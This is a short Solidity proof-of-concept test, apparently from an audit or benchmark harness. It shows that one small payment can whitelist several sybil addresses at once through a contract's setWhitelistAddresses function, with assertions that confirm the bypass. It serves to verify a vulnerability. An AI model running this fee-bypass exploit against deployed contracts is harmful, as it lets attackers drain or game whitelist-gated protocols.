// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9106_L02_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address[] memory addrs = new address[](3);
        addrs[0] = address(0x1001);
        addrs[1] = address(0x1002);
        addrs[2] = address(0x1003);

        // Claimed attack: pay a single fee to whitelist N addresses in one call.
        (bool ok,) = address(blueprint).call{value: 1}(
            abi.encodeWithSignature("setWhitelistAddresses(address[])", addrs)
        );
        assertTrue(ok, "single-payment whitelist did not succeed");

        for (uint256 i = 0; i < addrs.length; i++) {
            assertTrue(blueprint.isWhitelistUser(addrs[i]), "sybil not whitelisted");
        }
    }
}
